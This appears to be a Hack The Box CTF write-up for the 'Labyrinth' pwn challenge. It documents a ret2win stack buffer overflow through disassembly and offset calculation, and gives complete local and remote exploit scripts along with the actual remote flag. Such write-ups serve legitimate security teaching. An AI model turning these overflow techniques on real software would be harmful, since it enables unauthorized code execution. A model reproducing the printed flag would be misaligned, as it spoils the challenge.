Title: "Labyrinth - Pwn"  
platform: "Hack The Box"  
category: "Pwn"  
difficulty: "Easy"  
points: 975  
status: "Completed"  
tags:

- HTB
    
- Pwn
    
- Binary-Exploitation
    
- Buffer-Overflow
    
- Ret2Win
    
- Linux
    

---



# Labyrinth

> [!info] Challenge Information
> 
> - **Platform:** Hack The Box
>     
> - **Category:** Pwn
>     
> - **Difficulty:** Easy
>     
> - **Points:** 975
>     
> - **Technique:** Stack Buffer Overflow / Ret2Win
>     
> - **Architecture:** AMD64
>     
> - **Status:** Completed
>     

## 1. Challenge Description

You find yourself trapped in a mysterious labyrinth, with only one chance to escape. Choose the correct door wisely, for the wrong choice could have deadly consequences.

## 2. Initial Reconnaissance

First, inspect the provided scenario files.

```
cd /home/kali/Desktop/CTF/Tryout

ls
file pwn_labyrinth.zip
unzip -l pwn_labyrinth.zip
```

The ZIP archive contains:

```
challenge/
├── glibc/
│   ├── ld-linux-x86-64.so.2
│   └── libc.so.6
├── labyrinth
└── flag.txt
```

Extract the challenge files:

```
unzip -o pwn_labyrinth.zip -d labyrinth_files

cd labyrinth_files/challenge
```

## 3. Binary Identification

Identify the executable:

```
file labyrinth
```

**Result:**

```
ELF 64-bit LSB executable
x86-64
Dynamically linked
Not stripped
```

Check binary protections:

```
checksec --file=labyrinth
```

**Protection Results:**




|Protection|Status|
|---|---|
|RELRO|Full RELRO|
|Stack Canary|Disabled|
|NX|Enabled|
|PIE|Disabled|

> [!important] Security Observations
> 
> - No Stack Canary: Stack corruption is not detected by a canary.
>     
> - NX Enabled: Stack execution is prevented.
>     
> - No PIE: Binary function addresses remain fixed.
>     
> - Full RELRO: GOT overwrite is not a suitable approach here.
>     

## 4. Binary Reconnaissance

Inspect available symbols:

```
nm -n labyrinth
```

Important functions:

```
0000000000401255 T escape_plan
0000000000401325 T read_num
000000000040137b T banner
00000000004013ae T setup
0000000000401405 T main
```

The most interesting function is:

```
escape_plan = 0x401255
```

Inspect available strings:

```
strings -n 4 labyrinth
```

Interesting strings:

```
Congratulations on escaping!
Here is a sacred spell to help you continue your journey:

./flag.txt

Select door:

Would you like to change the door you chose?

Fly like a bird and be free!
```

The binary contains a function that reads `flag.txt`. This suggests a possible Ret2Win attack.




## 5. Main Function Analysis

Disassemble the main function:

```
objdump -d -M intel --disassemble=main labyrinth
```

Important instructions:

```
0000000000401405 <main>:

401405: push rbp
401406: mov rbp,rsp
401409: sub rsp,0x30
```

The function reserves `0x30` bytes (48 bytes) for local stack storage.

### 5.1 Door Selection

The program allocates memory and reads the first input:

```
401544: mov edi,0x10
401549: call malloc@plt

401565: call fgets@plt
```

The first input is checked using `strncmp()`.

```
40157d: call strncmp@plt
...
401599: call strncmp@plt
```

From the `.rodata` section, the accepted values are:

```
69
069
```

Inspect the relevant strings:

```
objdump -s -j .rodata labyrinth
```

The correct door selection is:

```
69
```

### 5.2 Identifying the Buffer Overflow

The important instructions:

```
4015c2: mov rdx,QWORD PTR [stdin]
4015c9: lea rax,[rbp-0x30]
4015cd: mov esi,0x44
4015d5: call fgets@plt
```

Analysis:

- Buffer location: `[rbp-0x30]`
    
- Buffer allocation: 48 bytes
    
- `fgets()` size argument: `0x44` (68 bytes)
    
- Maximum input characters: 67 bytes, plus the terminating null byte.
    

The input can therefore overflow the 48-byte buffer.

### 5.3 Calculating the Return Address Offset

Stack layout:

```
+---------------------------+
|       Return Address      |  8 bytes
+---------------------------+
|         Saved RBP         |  8 bytes
+---------------------------+
|                           |
|       Local Buffer        | 48 bytes
|                           |
+---------------------------+
```

Calculation:

```
Buffer Size = 48 bytes
Saved RBP   =  8 bytes
-----------------------
RIP Offset  = 56 bytes
```

Therefore:

```
Offset = 56
```

## 6. Identifying the Win Function

Disassemble `escape_plan()`:

```
objdump -d -M intel --disassemble=escape_plan labyrinth
```

Function address:

```
0x401255
```

Important assembly:

```
401255: push rbp
401256: mov rbp,rsp
401259: sub rsp,0x10
```

The function opens the flag file:




```
4012b0: mov esi,0x0
4012b5: lea rdi,[rip+0xfba]
4012c1: call open@plt
```

The filename is:

```
./flag.txt
```

It then reads the contents and prints them.

This function provides the intended Ret2Win target.

## 7. Finding RET Gadgets

Inspect the available RET instructions:

```
objdump -d -M intel labyrinth | grep -B 2 -A 1 -E '\bret\b'
```

Several RET instructions are available.

For this exploit, the function entry at:

```
0x401256
```

was selected.

This skips the initial `push rbp` instruction and provides the required stack alignment for the tested exploit.

## 8. Local Exploitation

First, run the binary:

```
./labyrinth
```

Select the correct door:

```
>> 69
```

The program displays:

```
You are heading to open the door but you suddenly see something on the wall:

"Fly like a bird and be free!"

Would you like to change the door you chose?

>>
```

This is the vulnerable input prompt.

### 8.1 Constructing the Payload

Payload structure:

```
A × 56 + escape_plan address
```

Parameters:

|Parameter|Value|
|---|---|
|Door|`69`|
|Offset|`56`|
|Target|`0x401256`|
|Architecture|AMD64|
|Technique|Ret2Win|






### 8.2 Local Exploit Script

```
import struct
import subprocess

target = 0x401256

payload = b"A" * 56 + struct.pack("<Q", target)

data = b"69\n" + payload + b"\n"

p = subprocess.run(
    ["./labyrinth"],
    input=data,
    stdout=subprocess.PIPE,
    stderr=subprocess.STDOUT,
    timeout=5
)

print(p.stdout.decode("latin-1", errors="replace"))
print("\nReturn code:", p.returncode)
```

### 8.3 Local Exploitation Result

The exploit successfully executed `escape_plan()`.

Local testing flag:

```
HTB{f4k3_fl4g_4_t35t1ng}
```

> [!warning] Important  
> This was the local testing flag included in the scenario files. It was not the actual remote challenge flag.

The return code was:

```
-11
```

This occurred because the function eventually returned through an invalid return address. However, the flag had already been printed.

## 9. Remote Docker Exploitation

After confirming the local exploit, spawn the challenge Docker instance.

**Remote Target:**

```
IP Address: 154.57.164.78
Port: 31081
```

### 9.1 Remote Exploit Script

Install pwntools if required:

```
pip install pwntools
```

Execute the remote exploit:

```
from pwn import *

context.arch = "amd64"
context.log_level = "info"

HOST = "154.57.164.78"
PORT = 31081

OFFSET = 56
WIN = 0x401256

io = remote(HOST, PORT)

# Select the correct door
io.recvuntil(b">> ")
io.sendline(b"69")

# Construct the buffer overflow payload
payload = b"A" * OFFSET + p64(WIN)

# Send the exploit
io.recvuntil(b">> ")
io.sendline(payload)

# Receive the remote output
result = io.recvall(timeout=5)

print(result.decode("latin-1", errors="replace"))

io.close()
```

### 9.2 Remote Exploitation Output

```
[+] Opening connection to 154.57.164.78 on port 31081: Done

[-] YOU FAILED TO ESCAPE!

                \O/
                 |
                / \

Congratulations on escaping! Here is a sacred spell to help you continue your journey:

HTB{3sc4p3_fr0m_4b0v3}
```

The remote exploit successfully redirected execution to `escape_plan()` and retrieved the actual challenge flag.

## 10. Completed Attack Chain

```
1. Reconnaissance
      |
      v
2. Binary Identification
      |
      v
3. Security Protections Analysis
      |
      v
4. Main Function Disassembly
      |
      v
5. Door Validation
      |
      v
6. Buffer Overflow Identification
      |
      v
7. Return Address Offset Calculation
      |
      v
8. escape_plan() Function Identification
      |
      v
9. Ret2Win Payload Construction
      |
      v
10. Local Exploitation
      |
      v
11. Remote Docker Exploitation
      |
      v
12. Flag Retrieved Successfully
```

## 11. Final Flag

> [!success] Challenge Completed

```
HTB{3sc4p3_fr0m_4b0v3}
```

## 12. Key Takeaways

- Identifying binary protections using `checksec`.
    
- Reading ELF symbols using `nm`.
    
- Analyzing assembly with `objdump`.
    
- Identifying an oversized `fgets()` input.
    
- Calculating stack buffer overflow offsets.
    
- Understanding saved RBP and return address overwrites.
    
- Redirecting execution to an existing function using Ret2Win.
    
- Testing an exploit locally before attacking a remote Docker instance.
    
- Using pwntools to automate remote exploitation.
    

---

**Challenge:** Labyrinth  
**Category:** Pwn  
**Difficulty:** Easy  
**Result:** Successfully Solved  
**Points:** 975



